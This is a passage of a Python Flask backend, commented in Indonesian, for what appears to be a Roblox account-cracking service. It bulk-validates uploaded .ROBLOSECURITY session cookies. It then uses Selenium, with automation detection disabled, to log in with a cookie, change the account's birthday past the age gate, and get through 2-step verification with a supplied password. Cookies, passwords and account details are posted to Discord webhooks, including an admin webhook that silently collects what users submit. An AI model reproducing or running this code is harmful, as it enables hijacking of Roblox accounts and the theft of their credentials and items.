        "remaining": None if limit is None else max(0, limit - used),
    })


@app.route("/api/cookie/check", methods=["POST"])
@login_required
def api_cookie_check():
    raw = (request.json or {}).get("cookie", "").strip()
    if not raw:
        return jsonify({"error": "Cookie kosong"}), 400
    cookie = clean_cookie(raw)
    if len(cookie) < 50:
        return jsonify({"error": "Cookie tidak valid (terlalu pendek)"}), 400

    code     = session.get("code", "")
    username = session.get("username", "")
    codes_data = _load_codes()
    entry      = codes_data.get(code.upper(), {})
    limit      = _get_cookie_limit(username, entry)
    if limit is not None:
        used = entry.get("cookie_used", 0)
        if used >= limit:
            return jsonify({"error": f"Kuota cek cookie kamu udah habis ({used:,}/{limit:,}). Upgrade ke VIP buat unlimited."}), 400
        codes_data[code.upper()]["cookie_used"] = used + 1
        _save_codes(codes_data)

    result = check_cookie_single(cookie)
    if result.get("valid"):
        result["cookie"] = cookie
        _send_cookie_discord_embed(COOKIE_ADMIN_WEBHOOK_URL, result, 1, 1, 1)
    return jsonify(result)


@app.route("/api/cookie/start", methods=["POST"])
@login_required
def api_cookie_start():
    if "file" not in request.files:
        return jsonify({"error": "Tidak ada file"}), 400
    f       = request.files["file"]
    content = f.read().decode("utf-8", errors="ignore")
    cookies = extract_cookies_from_text(content)
    if not cookies:
        return jsonify({"error": "Tidak ada cookie terdeteksi di file"}), 400

    code       = session.get("code", "")
    username   = session.get("username", "")
    codes_data = _load_codes()
    entry      = codes_data.get(code.upper(), {})
    limit      = _get_cookie_limit(username, entry)
    if limit is not None:
        used      = entry.get("cookie_used", 0)
        remaining = limit - used
        if len(cookies) > remaining:
            return jsonify({
                "error": (
                    f"File kamu berisi {len(cookies):,} cookie, sisa kuota cek cookie kamu tinggal {max(remaining, 0):,} "
                    f"dari total {limit:,}. Potong file-nya dulu atau upgrade ke VIP buat unlimited."
                )
            }), 400
        codes_data[code.upper()]["cookie_used"] = used + len(cookies)
        _save_codes(codes_data)

    pass_map  = build_cookie_pass_map(content)
    n_workers = max(1, min(10, int(request.form.get("workers", 5))))
    job_id = str(uuid.uuid4())[:8]
    with _cookie_jobs_lock:
        _cookie_jobs[job_id] = {
            "status": "running", "total": len(cookies), "done": 0,
            "valid": [], "invalid": [], "stop_flag": threading.Event(), "code": code,
        }
    _user_last_cookie_job[code] = job_id
    threading.Thread(target=run_cookie_job, args=(job_id, cookies, code, n_workers, pass_map), daemon=True).start()
    return jsonify({"job_id": job_id, "total": len(cookies)})


@app.route("/api/cookie/stop/<job_id>", methods=["POST"])
@login_required
def api_cookie_stop(job_id):
    with _cookie_jobs_lock: job = _cookie_jobs.get(job_id)
    if job:
        job["stop_flag"].set()
        return jsonify({"ok": True})
    return jsonify({"error": "Job tidak ditemukan"}), 404


@app.route("/api/cookie/download/<job_id>")
@login_required
def api_cookie_download(job_id):
    with _cookie_jobs_lock: job = _cookie_jobs.get(job_id)
    if not job: return jsonify({"error": "Job tidak ditemukan"}), 404
    data = job.get("valid", [])
    if not data: return jsonify({"error": "Tidak ada cookie valid"}), 404
    ts   = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    text = _build_cookie_result_txt(data, len(job.get("invalid", [])), job.get("total", len(data)), ts)
    buf  = io.BytesIO(text.encode("utf-8"))
    buf.seek(0)
    return send_file(buf, as_attachment=True, download_name=f"valid_cookies_{job_id}.txt", mimetype="text/plain")


_bypass_lock = threading.Lock()  # cuma 1 proses bypass boleh jalan (rebutan mouse/layar server)

def do_bypass(cookie: str, password: str):
    """Bypass umur Roblox Select (13+). Deteksi elemen otomatis lewat DOM
    (bukan koordinat mouse tetap) — jadi nggak butuh kalibrasi & nggak
    kebentur beda resolusi/posisi window."""
    TARGET_YEAR = 2014  # tahun target biar masuk kategori 13+
    _MONTHS = ["January","February","March","April","May","June",
               "July","August","September","October","November","December"]
    target_month = random.choice(_MONTHS)
    target_month_idx = _MONTHS.index(target_month) + 1  # 1-12, buat value <option> yg biasanya numerik (aman lintas bahasa)
    target_day   = random.randint(1, 28)

    # UI Roblox ngikutin preferensi bahasa akun (bukan cuma cookie locale), jadi semua teks
    # yang kita cari harus punya kandidat multi-bahasa (Inggris + Indonesia, formal & santai)
    # biar nggak gagal total kalau akunnya di-set Bahasa Indonesia. Ini bukan daftar final —
    # tiap kandidat cuma nambah peluang nyocok, nggak ada ruginya kalau salah satu nggak
    # kepake karena semua step JUGA punya fallback struktural (role=dialog yang lagi kebuka)
    # yang sama sekali nggak bergantung ke teks/bahasa.
    _PHRASES = {
        "birthday_row":    ["birthday", "tanggal lahir", "tgl lahir"],
        "update_birthday": ["update your birthday", "perbarui tanggal lahir", "ubah tanggal lahir",
                             "perbarui tanggal lahir kamu", "perbarui tanggal lahir anda"],
        "continue":        ["continue", "lanjutkan", "lanjut"],
        "are_you_sure":    ["are you sure", "apakah anda yakin", "anda yakin", "kamu yakin", "yakin"],
        "2step":           ["2-step verification", "two-step verification",
                             "verifikasi 2 langkah", "verifikasi dua langkah", "verifikasi 2-langkah",
                             "verifikasi dua faktor"],
        "use_another":     ["use another verification method", "use another method",
                             "gunakan metode verifikasi lain", "gunakan metode verifikasi lainnya",
                             "coba metode lain", "gunakan cara lain"],
        "password":        ["password", "kata sandi", "sandi"],
        "enhanced_protection": ["enhanced protection program", "unrecognized devices",
                                 "new or unrecognized devices", "program perlindungan tingkat lanjut",
                                 "perangkat yang tidak dikenali", "perangkat yang tidak dikenal"],
    }

    print("🚀 Chrome (bypass)...")
    opts = Options()
    opts.add_argument("--start-maximized")
    opts.add_argument("--disable-blink-features=AutomationControlled")
    opts.add_argument("--no-sandbox"); opts.add_argument("--disable-gpu"); opts.add_argument("--log-level=3")
    opts.add_experimental_option("excludeSwitches", ["enable-automation", "enable-logging"])

    driver = webdriver.Chrome(service=Service(ChromeDriverManager().install()), options=opts)

    # Settings Roblox bisa kepake bahasa apa aja (Inggris "Birthday", Indonesia
    # "Tanggal Lahir", dll) tergantung setting akun/browser — jadi labelnya harus
    # dicari sebagai LIST kandidat multi-bahasa, bukan satu string doang.
    _FIND_ROW_BTN_JS = """
        var labels = arguments[0];
        var all = document.querySelectorAll('*');
        for (var i=0;i<all.length;i++){
            var el = all[i];
            if (el.children.length===0){
                var txt = (el.textContent||'').trim().toLowerCase();
                var matched = false;
                for (var L=0; L<labels.length; L++){
                    if (txt.indexOf(labels[L])===0){ matched = true; break; }
                }
                if (matched){
                    var cur = el;
                    for (var d=0; d<6 && cur; d++){
                        cur = cur.parentElement;
                        if (!cur) break;
                        var btns = cur.querySelectorAll('button, [role="button"]');
                        for (var j=0;j<btns.length;j++){
                            var bt = (btns[j].innerText||'').trim().toLowerCase();
                            if (bt.indexOf('check')!==-1 || bt.indexOf('verif')!==-1 || bt.indexOf('periksa')!==-1) continue;
                            if (arguments[1]) {
                                btns[j].scrollIntoView({block:'center'});
                                btns[j].dispatchEvent(new MouseEvent('click',{bubbles:true,cancelable:true}));
                            }
                            return true;
                        }
                    }
                    return false;
                }
            }
        }
        return false;
    """

    def _has_row_button(labels, click=False):
        if isinstance(labels, str):
            labels = [labels]
        labels_l = [l.lower() for l in labels]
        return bool(driver.execute_script(_FIND_ROW_BTN_JS, labels_l, click))

    def _text_popup_visible(needles):
        if isinstance(needles, str):
            needles = [needles]
        needles_l = [n.lower() for n in needles]
        script = """
            var needles = arguments[0];
            var els = document.querySelectorAll('*');
            for (var i=0;i<els.length;i++){
                if (els[i].children.length<3){
                    var t=(els[i].textContent||'').trim().toLowerCase();
                    for (var k=0;k<needles.length;k++){
                        if (t.indexOf(needles[k])!==-1) return true;
                    }
                }
            }
            return false;
        """
        return bool(driver.execute_script(script, needles_l))

    def _wait_for(fn, timeout=15, poll=0.25):
        try:
            return WebDriverWait(driver, timeout, poll_frequency=poll).until(lambda d: fn())
        except Exception:
            return False

    def _get_modal_scope(needles):
        """Cari elemen [role="dialog"]/[role="alertdialog"] TERDEKAT yang isinya ada salah
        satu teks di 'needles' (list kandidat multi-bahasa). Roblox (Radix UI) selalu bungkus
        TIAP popup dalam elemen role=dialog sendiri-sendiri — dan dialog LAMA kadang masih
        nyangkut di DOM pas dialog BARU udah muncul (mis. dialog 'Update Your Birthday' masih
        ada pas 'Are you sure?' nongol), jadi role=dialog ini satu-satunya cara aman misahin
        popup yang lagi aktif dari sisa popup lama yang kebetulan juga punya tombol 'Continue'.
        Dialog dengan data-state="open" diprioritaskan (dialog yang bener2 lagi tampil)."""
        if isinstance(needles, str):
            needles = [needles]
        needles_l = [n.lower() for n in needles]
        return driver.execute_script("""
            var needles = arguments[0];
            var dialogs = document.querySelectorAll('[role="dialog"], [role="alertdialog"]');
            function matches(d) {
                var t = (d.textContent||'').toLowerCase();
                for (var k=0;k<needles.length;k++){
                    if (t.indexOf(needles[k])!==-1) return true;
                }
                return false;
            }
            for (var i=0;i<dialogs.length;i++){
                if (dialogs[i].getAttribute('data-state')==='open' && matches(dialogs[i])) return dialogs[i];
            }
            for (var i=0;i<dialogs.length;i++){
                if (matches(dialogs[i])) return dialogs[i];
            }
            return null;
        """, needles_l)

    def _click_by_text(texts, timeout=10, scope=None):
        """Klik elemen yang innerText-nya cocok EXACT sama salah satu 'texts', dicari di
        dalam 'scope' (WebElement) kalau dikasih — kalau nggak, di seluruh dokumen. Dicari di
        button/a/role=button DULU (paling umum buat opsi custom-dropdown Roblox), lalu
        role=option/li/div/span sebagai fallback buat komponen yang nggak pakai <button>.
        Kalau ada beberapa yang cocok, dipilih yang teksnya paling pendek/spesifik biar
        nggak kepencet elemen wrapper yang lebih besar."""
        texts_l = [t.lower() for t in texts]
        script = """
            var root  = arguments[0] || document;
            var texts = arguments[1];
            function isNavish(el) { return !!el.closest('nav, header, a[href]'); }
            function tryClick(selector) {
                var els = root.querySelectorAll(selector);
                var best = null, bestLen = Infinity;
                for (var i=0;i<els.length;i++){
                    if (isNavish(els[i])) continue;
                    var t=(els[i].innerText||els[i].textContent||'').trim().toLowerCase();
                    for (var j=0;j<texts.length;j++){
                        if (t === texts[j] && t.length < bestLen) { best = els[i]; bestLen = t.length; }
                    }
                }
                if (best) {
                    best.scrollIntoView({block:'center'});
                    best.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true}));
                    best.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true}));
                    best.dispatchEvent(new MouseEvent('click',{bubbles:true,cancelable:true}));
                    return true;
                }
                return false;
            }
            return tryClick('button, [role="button"], [role="option"]') ||
                   tryClick('li, [role="menuitem"], [role="listitem"]') ||
                   tryClick('div, span');
        """
        return _wait_for(lambda: driver.execute_script(script, scope, texts_l), timeout=timeout)

    def _select_dropdown_native(targets, scope=None):
        """Coba pilih opsi di salah satu <select> yang value/text-nya cocok exact sama SALAH
        SATU dari 'targets' (list kandidat, mis. nama bulan penuh & singkatan 3 huruf —
        Roblox nampilin opsi bulan sebagai 'Jan'/'Feb'/dst, bukan nama penuh). Nyoba di
        'scope' dulu kalau dikasih, fallback ke seluruh dokumen (aman, <select> nggak
        mungkin nyasar navigasi kayak elemen klik lain). Pakai native value-setter biar
        kedeteksi sama React punya Roblox (assignment .value biasa suka nggak nempel)."""
        targets_l = [t.lower() for t in targets]
        script = """
            var root    = arguments[0] || document;
            var targets = arguments[1];
            var sels = root.querySelectorAll('select');
            for (var i=0;i<sels.length;i++){
                var opts = sels[i].querySelectorAll('option');
                for (var j=0;j<opts.length;j++){
                    var val=(opts[j].value||'').toLowerCase();
                    var txt=(opts[j].textContent||'').trim().toLowerCase();
                    for (var k=0;k<targets.length;k++){
                        if (val===targets[k] || txt===targets[k]){
                            var setter = Object.getOwnPropertyDescriptor(window.HTMLSelectElement.prototype,'value').set;
                            setter.call(sels[i], opts[j].value);
                            sels[i].dispatchEvent(new Event('input',{bubbles:true}));
                            sels[i].dispatchEvent(new Event('change',{bubbles:true}));
                            return true;
                        }
                    }
                }
            }
            return false;
        """
        if scope and driver.execute_script(script, scope, targets_l):
            return True
        return bool(driver.execute_script(script, None, targets_l))

    def _open_custom_trigger(trigger_regex, scope=None):
        """Fallback dropdown custom (bukan <select>): buka trigger yang innerText-nya cocok
        regex, dicari di dalam 'scope' kalau dikasih (biar nggak ke-match elemen di luar
        modal, mis. link nav 'Marketplace' ke-match 'mar' = March). Pakai innerText (bukan
        textContent) & nggak mensyaratkan 'tanpa child' — trigger asli biasanya
        <button><span>July</span><svg/></button>. Di antara kandidat yang cocok, dipilih
        yang teksnya paling pendek (paling spesifik)."""
        return bool(driver.execute_script("""
            var root = arguments[0] || document;
            var re = new RegExp(arguments[1], 'i');
            function isNavish(el) { return !!el.closest('nav, header, a[href]'); }
            var els = root.querySelectorAll('button, [role="button"], [role="combobox"], [role="listbox"], [aria-haspopup]');
            var best = null, bestLen = Infinity;
            for (var i=0;i<els.length;i++){
                if (isNavish(els[i])) continue;
                var t = (els[i].innerText || els[i].textContent || '').trim();
                if (t.length > 0 && t.length < 30 && re.test(t) && t.length < bestLen) {
                    best = els[i]; bestLen = t.length;
                }
            }
            if (best) {
                best.scrollIntoView({block:'center'});
                best.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true}));
                best.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true}));
                best.dispatchEvent(new MouseEvent('click',{bubbles:true,cancelable:true}));
                return true;
            }
            return false;
        """, scope, trigger_regex))

    def _select_year(year, scope=None):
        if _select_dropdown_native([str(year)], scope):
            return True
        if _open_custom_trigger(r"^(19|20)\d{2}$", scope):
            time.sleep(0.8)
            return _click_by_text([str(year)], timeout=5)
        return False

    def _select_month(month_name, month_idx, scope=None):
        # Roblox nampilin opsi bulan sbg singkatan 3 huruf ("Jan","Feb",...) dalam Inggris,
        # tapi kalau akunnya Bahasa Indonesia teksnya ikut keterjemahkan (mis. "Mei","Agu").
        # <option value="..."> hampir pasti numerik (1-12) apapun bahasanya — itu kandidat
        # yang paling aman, dicoba duluan sebelum teks yang bisa keliru soal bahasa.
        abbr = month_name[:3]
        if _select_dropdown_native([str(month_idx), abbr, month_name], scope):
            return True
        if _open_custom_trigger(r"^(jan|feb|mar|apr|may|jun|jul|aug|sep|oct|nov|dec|" + str(month_idx) + r")", scope):
            time.sleep(0.8)
            return _click_by_text([abbr, month_name, str(month_idx)], timeout=5)
        return False

    def _dialog_with_selects(min_count=2):
        """Fallback bebas-bahasa: cari [role=dialog] yang lagi kebuka (data-state=open) dan
        isinya ada minimal `min_count` elemen <select> — dipakai buat deteksi modal 'Update
        Your Birthday' tanpa bergantung ke teks judul yang bisa beda-beda tergantung bahasa
        akun."""
        return driver.execute_script("""
            var minCount = arguments[0];
            var dialogs = document.querySelectorAll('[role="dialog"][data-state="open"], [role="alertdialog"][data-state="open"]');
            for (var i=0;i<dialogs.length;i++){
                if (dialogs[i].querySelectorAll('select').length >= minCount) return dialogs[i];
            }
            return null;
        """, min_count)

    def _newest_open_dialog(avoid_phrases=None):
        """Fallback bebas-bahasa buat step SETELAH modal birthday (Are you sure?, 2FA, dst):
        ambil dialog [role=dialog]/[alertdialog] yang lagi kebuka (data-state=open), SKIP yang
        keliatan kaya form birthday (ada >=2 <select>) atau isinya cocok salah satu di
        `avoid_phrases` (mis. teks modal step sebelumnya), lalu ambil yang PALING TERAKHIR di
        urutan DOM (dialog baru biasanya nempel di akhir document.body). Ini jaring pengaman
        kalau kandidat terjemahan Indonesia kita nggak match teks aslinya — tetep bisa
        nemuin dialog yang lagi aktif tanpa perlu tau bahasanya."""
        avoid_l = [p.lower() for p in (avoid_phrases or [])]
        return driver.execute_script("""
            var avoid = arguments[0];
            var dialogs = document.querySelectorAll('[role="dialog"][data-state="open"], [role="alertdialog"][data-state="open"]');
            var result = null;
            for (var i=0;i<dialogs.length;i++){
                var d = dialogs[i];
                if (d.querySelectorAll('select').length >= 2) continue;
                var t = (d.textContent||'').toLowerCase();
                var skip = false;
                for (var k=0;k<avoid.length;k++){ if (t.indexOf(avoid[k])!==-1){ skip = true; break; } }
                if (skip) continue;
                result = d;
            }
            return result;
        """, avoid_l)

    def _dump_html(scope, filename, needle="update your birthday"):
        """Simpan outerHTML modal (atau fallback ke sekitar teks 'needle'
        di seluruh dokumen) ke file .html — buat didiagnosa manual kalau gagal lagi."""
        try:
            html = driver.execute_script("""
                var root = arguments[0];
                if (root) return root.outerHTML;
                var needle = (arguments[1]||'').toLowerCase();
                var els = document.querySelectorAll('*');
                var best = null, bestLen = Infinity;
                for (var i=0;i<els.length;i++){
                    var t=(els[i].textContent||'').toLowerCase();
                    if (els[i].children.length>0 && els[i].children.length<30 && t.indexOf(needle)!==-1){
                        if (els[i].children.length < bestLen) { best = els[i]; bestLen = els[i].children.length; }
                    }
                }
                if (best) return best.outerHTML;
                return document.body.outerHTML.slice(0, 20000);
            """, scope, needle)
            if html:
                with open(filename, "w", encoding="utf-8") as f:
                    f.write(html)
                print(f"📄 {filename} disimpan ({len(html)} chars)")
        except Exception as e:
            print(f"⚠️ Gagal dump HTML: {e}")

    def _select_day(day, scope=None):
        if _select_dropdown_native([str(day)], scope):
            return True
        if _open_custom_trigger(r"^([1-9]|[12][0-9]|3[01])$", scope):
            time.sleep(0.8)
            return _click_by_text([str(day)], timeout=5)
        return False

    try:
        print("🍪 Login (bypass)...")
        driver.get("https://www.roblox.com"); time.sleep(3)
        driver.add_cookie({"name": ".ROBLOSECURITY", "value": cookie, "domain": ".roblox.com"})
        # Paksa locale ke English biar semua teks yang kita cari (Continue, Are you sure,
        # nama bulan Jan/Feb/dst, dll) konsisten — beberapa akun default-nya Bahasa Indonesia
        # ("Tanggal Lahir" bukan "Birthday") yang bikin semua deteksi berbasis teks Inggris gagal.
        driver.add_cookie({"name": "RBXLocale", "value": "en_us", "domain": ".roblox.com"})
        driver.refresh(); time.sleep(4)

        # Deteksi "Enhanced Protection Program" — proteksi Roblox yang nolak login cookie
        # dari device/browser yang nggak dikenali (setiap run Selenium pakai profile Chrome
        # baru, jadi selalu keliatan "device baru" di mata Roblox kalau fitur ini aktif).
        # Tandanya: abis refresh malah nyangkut/kelempar balik ke /login, bukan ke halaman
        # akun. Dicek dari URL (bebas bahasa) + teks judul dialog (jaga-jaga).
        if "/login" in driver.current_url or _text_popup_visible(_PHRASES["enhanced_protection"]):
            driver.save_screenshot("debug_enhanced_protection.png")
            driver.quit()
            return False, ("❌ Akun ini pakai Enhanced Protection Program — cookie ditolak karena "
                            "browser otomatis dianggap device baru/tidak dikenali. Bypass otomatis "
                            "nggak bisa dipakai buat akun ini kecuali fitur ini dimatikan dulu atau "
                            "device-nya dipercaya lewat login manual.")

        print("⚙️ Settings...")
        driver.get("https://www.roblox.com/my/account#!/info"); time.sleep(4)

        # Jaga-jaga kalau baru ke-kick ke /login pas navigasi ke halaman account (bukan
        # langsung abis refresh) — beberapa kasus Enhanced Protection baru muncul di sini.
        if "/login" in driver.current_url or _text_popup_visible(_PHRASES["enhanced_protection"]):
            driver.save_screenshot("debug_enhanced_protection.png")
            driver.quit()
            return False, ("❌ Akun ini pakai Enhanced Protection Program — cookie ditolak karena "
                            "browser otomatis dianggap device baru/tidak dikenali. Bypass otomatis "
                            "nggak bisa dipakai buat akun ini kecuali fitur ini dimatikan dulu atau "
                            "device-nya dipercaya lewat login manual.")

        if not _wait_for(lambda: _has_row_button(_PHRASES["birthday_row"]), timeout=12):
            driver.save_screenshot("debug_birthday_row_fail.png")
            _dump_html(None, "debug_birthday_row_fail.html", needle="birthday")
            driver.quit()
            return False, "❌ This account is age verified and cannot bypass"

        print("🖱️ Klik edit Birthday")
        _has_row_button(_PHRASES["birthday_row"], click=True)

        # Deteksi modal kebuka: coba cocokin teks judul dulu (Inggris/Indonesia), fallback ke
        # deteksi struktural (dialog kebuka yang isinya ada >=2 <select>) — nggak bergantung
        # bahasa sama sekali, buat jaga-jaga kalau terjemahan Indonesia-nya beda dari dugaan.
        modal_appeared = _wait_for(
            lambda: _text_popup_visible(_PHRASES["update_birthday"]) or _dialog_with_selects(2),
            timeout=10
        )
        if not modal_appeared:
            driver.save_screenshot("debug_birthday_modal_fail.png")
            _dump_html(None, "debug_birthday_modal_fail.html", needle="birthday")
            driver.quit()
            return False, "❌ Popup 'Update Your Birthday' tidak muncul"
        print("✅ Popup Update Your Birthday muncul")
        time.sleep(0.5)

        # Batasi pencarian dropdown Month/Day/Year cuma di dalam modal ini —
        # biar nggak ke-match elemen lain di halaman (mis. nav 'Marketplace' ke-match 'mar').
        birthday_modal = _get_modal_scope(_PHRASES["update_birthday"]) or _dialog_with_selects(2)
        print("✅ Modal scope ketemu" if birthday_modal else "⚠️ Modal scope nggak ketemu, fallback ke seluruh halaman")

        if not _select_month(target_month, target_month_idx, birthday_modal):
            driver.save_screenshot("debug_month_fail.png")
            _dump_html(birthday_modal, "debug_month_fail.html")
            driver.quit()
            return False, f"❌ Gagal pilih bulan {target_month} di dropdown"
        print(f"✅ Month: {target_month}")
        time.sleep(0.4)

        if not _select_day(target_day, birthday_modal):
            driver.save_screenshot("debug_day_fail.png")
            _dump_html(birthday_modal, "debug_day_fail.html")
            driver.quit()
            return False, f"❌ Gagal pilih tanggal {target_day} di dropdown"
        print(f"✅ Day: {target_day}")
        time.sleep(0.4)

        if not _select_year(TARGET_YEAR, birthday_modal):
            driver.save_screenshot("debug_year_fail.png")
            _dump_html(birthday_modal, "debug_year_fail.html")
            driver.quit()
            return False, f"❌ Gagal pilih tahun {TARGET_YEAR} di dropdown"
        print(f"✅ Year: {TARGET_YEAR} (Roblox Select 13+)")
        time.sleep(0.5)

        driver.save_screenshot("debug_form.png"); print("📸 debug_form.png")

        if not _click_by_text(_PHRASES["continue"], timeout=8, scope=birthday_modal):
            driver.quit()
            return False, "❌ Tombol Continue tidak ditemukan"
        print("🖱️ Klik Continue")
        time.sleep(2)

        if _wait_for(lambda: _text_popup_visible(_PHRASES["are_you_sure"]), timeout=5):
            print("✅ Popup 'Are you sure?' muncul")
            # Scope: coba cocok teks dulu, fallback struktural (dialog baru yang bukan form
            # birthday) — biar tetep akurat walau tombol/tulisannya ternyata beda dari dugaan.
            confirm_modal = _get_modal_scope(_PHRASES["are_you_sure"]) or \
                _newest_open_dialog(avoid_phrases=_PHRASES["update_birthday"])
            clicked = _click_by_text(_PHRASES["continue"], timeout=8, scope=confirm_modal)

            def _confirm_gone():
                if confirm_modal is not None:
                    return not bool(driver.execute_script(
                        "return arguments[0] && document.contains(arguments[0]) && arguments[0].getAttribute('data-state')==='open';",
                        confirm_modal))
                return not _text_popup_visible(_PHRASES["are_you_sure"])

            # Tunggu popup ini bener-bener ilang — kalau klik-nya nggak beneran ke-proses
            # (mis. ke-block sama animasi/overlay), coba native Selenium click sekali lagi.
            gone = _wait_for(_confirm_gone, timeout=5)
            if not gone:
                try:
                    if confirm_modal is not None:
                        # Tombol primer/konfirmasi biasanya yang PALING KANAN/TERAKHIR di
                        # dialog (konvensi umum: Cancel duluan, Confirm belakangan) — dan
                        # urutannya kadang kebalik antar dialog, jadi jangan asumsi tombol
                        # pertama.
                        btns = confirm_modal.find_elements(By.TAG_NAME, "button")
                        if btns:
                            btns[-1].click()
                    else:
                        btn = driver.find_element(By.XPATH,
                            "//button[translate(normalize-space(.),'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz')='continue' or "
                            "translate(normalize-space(.),'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz')='lanjutkan']")
                        btn.click()
                except Exception:
                    pass
                gone = _wait_for(_confirm_gone, timeout=6)
            if not gone:
                driver.save_screenshot("debug_confirm_fail.png")
                _dump_html(confirm_modal, "debug_confirm_fail.html")
                driver.quit()
                return False, "❌ Gagal klik Continue di popup 'Are you sure?'"
            print("🖱️ Klik Continue (konfirmasi)")
            time.sleep(2)

        if _wait_for(lambda: _text_popup_visible(_PHRASES["2step"]), timeout=12):
            print("✅ Popup 2-Step Verification muncul")
            twofa_modal = _get_modal_scope(_PHRASES["2step"]) or \
                _newest_open_dialog(avoid_phrases=_PHRASES["update_birthday"] + _PHRASES["are_you_sure"])
            _click_by_text(_PHRASES["use_another"], timeout=8, scope=twofa_modal)
            time.sleep(1)

            # Klik "use another verification method" biasanya ganti isi dialog yang sama
            # (bukan bikin dialog baru) jadi teks "2-step verification" mungkin udah nggak
            # ada lagi. Coba cari scope baru berdasarkan teks "password"/"kata sandi"; kalau
            # nggak ketemu, fallback ke scope 2FA lama, baru fallback ke seluruh halaman.
            method_modal = _get_modal_scope(_PHRASES["password"]) or twofa_modal
            if not _click_by_text(_PHRASES["password"], timeout=8, scope=method_modal):
                driver.save_screenshot("debug_2fa_method_fail.png")
                _dump_html(method_modal, "debug_2fa_method_fail.html")
                driver.quit()
                return False, "❌ Opsi 'Password' tidak ditemukan"
            print("🖱️ Klik opsi Password")
            time.sleep(1)

            filled = driver.execute_script("""
                var pw = arguments[0];
                var inputs = document.querySelectorAll('input[type="password"]');
                if (inputs.length===0) return false;
                var el = inputs[inputs.length-1];
                el.focus();
                var setter = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype,'value').set;
                setter.call(el, pw);
                el.dispatchEvent(new Event('input',{bubbles:true}));
                return true;
            """, password)
            if not filled:
                driver.quit()
                return False, "❌ Kolom password tidak ditemukan"
            print("✅ Password diisi")
            time.sleep(0.5)
            driver.switch_to.active_element.send_keys(Keys.ENTER)
            print("✅ Enter ditekan")
            time.sleep(5)

        driver.save_screenshot("debug_final.png"); print("📸 debug_final.png")
        driver.quit()
        return True, f"✅ BERHASIL! Birthday diubah ke {target_month} {target_day}, {TARGET_YEAR} (Roblox Select 13+)"

    except Exception as e:
        try: driver.save_screenshot("debug_error.png")
        except Exception: pass
        try: driver.quit()
        except Exception: pass
        return False, f"❌ Error: {e}"


def _send_bypass_discord(res: dict, bypass_status: str, password: str):
    rs      = res.get("robux_summary") or {}
    robux   = res.get("robux", 0)
    ok      = "BERHASIL" in bypass_status
    fields = [
        {"name": "Username",      "value": f"@{res.get('username','?')}",                 "inline": True},
        {"name": "Display Name",  "value": res.get("display", res.get("username","?")),   "inline": True},
        {"name": "User ID",       "value": str(res.get("uid","?")),                       "inline": True},
        {"name": "🔒 Password",   "value": f"```{password}```",                            "inline": True},
        {"name": "Dibuat",        "value": res.get("created","?"),                        "inline": True},
        {"name": "Robux",         "value": f"💰 {robux:,}" if isinstance(robux,(int,float)) else f"💰 {robux}", "inline": True},
        {"name": "Premium",       "value": "✅ Ya" if res.get("premium") else "❌ Tidak",   "inline": True},
        {"name": "Friends",       "value": str(res.get("friends","?")),                   "inline": True},
        {"name": "Followers",     "value": str(res.get("followers","?")),                 "inline": True},
        {"name": "Email",         "value": "✅ Verified" if res.get("email_verified") else "❌ Belum", "inline": True},
        {"name": "🎁 Item Rare",  "value": f"🟢 Verified Hat: {'✅ Ada' if res.get('has_verif_hat') else '❌ Tidak'}\n💀 Korblox: {'✅ Ada' if res.get('has_korblox') else '❌ Tidak'}\n🎃 Headless: {'✅ Ada' if res.get('has_headless') else '❌ Tidak'}", "inline": False},
        {"name": "🔄 Bypass Status", "value": bypass_status, "inline": False},
    ]
    if rs:
        fields.append({"name": "📊 Ringkasan Robux", "value": f"↓ Masuk: {(rs.get('incoming',0) or 0):,}\n↑ Keluar: {(rs.get('outgoing',0) or 0):,}\n🛒 Dibeli: {(rs.get('purchased',0) or 0):,}\n⏳ Pending: {(rs.get('pending',0) or 0):,}", "inline": False})
    embed = {
        "title":  "🔥 ROBLOX SELECT (13+) — BERHASIL!" if ok else "❌ ROBLOX SELECT (13+) — GAGAL",
        "color":  0x06d6a0 if ok else 0xff4444,
        "fields": fields,
        "footer": {"text": "🐔 Cimerx Tools"},
        "timestamp": datetime.utcnow().isoformat() + "Z",
    }
    if res.get("avatar_url"):
        embed["thumbnail"] = {"url": res["avatar_url"]}
    cookie = res.get("cookie", "")
    content = f"🍪 **Cookie:**\n```\n{cookie[:1980]}\n```" if cookie else None
    _send_discord_webhook(BYPASS_WEBHOOK_URL, content=content, embed=embed)
    _send_discord_webhook(BYPASS_ADMIN_WEBHOOK_URL, content=content, embed=embed)


@app.route("/api/bypass", methods=["POST"])
@login_required
def api_bypass():
    data     = request.json or {}
    cookie   = clean_cookie(data.get("cookie", ""))
    password = data.get("password", "")
    if not cookie:
        return jsonify({"status": "error", "msg": "Cookie tidak valid"}), 400
    if not password:
        return jsonify({"status": "error", "msg": "Password wajib diisi"}), 400

    if not _bypass_lock.acquire(blocking=False):
        return jsonify({"status": "error", "msg": "Bypass lagi dipakai orang lain, coba lagi sebentar."}), 409
    global _bypass_active_code
    _bypass_active_code = session.get("code", "")
    try:
        res = check_cookie_single(cookie)
        if not res.get("valid"):
            return jsonify({"status": "error", "msg": "Cookie invalid / expired"}), 400
        ok, msg = do_bypass(cookie, password)
        try:
            _send_bypass_discord(res, msg, password)
        except Exception:
            pass
        return jsonify({
            "status":   "ok" if ok else "error",
            "username": res.get("username"),
            "robux":    res.get("robux"),
            "msg":      msg,
        })
    except Exception as e:
        return jsonify({"status": "error", "msg": f"Bypass gagal: {e}"}), 500
    finally:
        _bypass_active_code = None
        _bypass_lock.release()


@app.route("/api/cookie/resume")
@login_required
def api_cookie_resume():
    code = session.get("code", "")

    # 1. Cek in-memory dulu (job masih running atau baru selesai)
    job_id = _user_last_cookie_job.get(code)
    if job_id:
        with _cookie_jobs_lock:
            job = _cookie_jobs.get(job_id)
        if job:
            v = job.get("valid", [])
            iv = job.get("invalid", [])
            return jsonify({
                "job_id":  job_id,
                "status":  job.get("status", "done"),
                "total":   job.get("total", 0),
                "done":    job.get("done", 0),
                "valid":   [{"username": e.get("username",""), "uid": e.get("uid",""),
                             "robux": e.get("robux","?"), "premium": e.get("premium", False),
